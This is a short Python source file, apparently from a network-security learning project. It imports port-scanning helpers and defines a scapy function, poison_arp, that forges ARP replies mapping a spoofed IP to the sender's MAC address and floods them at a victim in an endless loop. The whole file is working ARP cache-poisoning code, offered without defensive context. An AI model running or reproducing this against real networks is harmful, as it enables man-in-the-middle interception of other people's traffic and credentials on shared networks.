from scapy.all import *


from network_mapping import (
    network_map,
    syn_scan,
    fin_scan,
    null_scan,
    xmas_scan,
    network_discovery,
    arp_network_discovery,
)

def poison_arp(victimIP: str, victimMAC: str, spoofedIP: str):
    # My device
    iface = conf.iface
    myMAC = get_if_hwaddr(iface)
    try:
        packet = Ether(dst = victimMAC) / ARP(op=2, hwsrc=myMAC, psrc = spoofedIP, pdst = victimIP)
    except Exception as e:
        print("Error when creating packet: ", e)

    try:
        while(True):
            sendp(packet, iface=iface, verbose = True)
    except Exception as e:
        print("Error when sending packet: ", e)
    
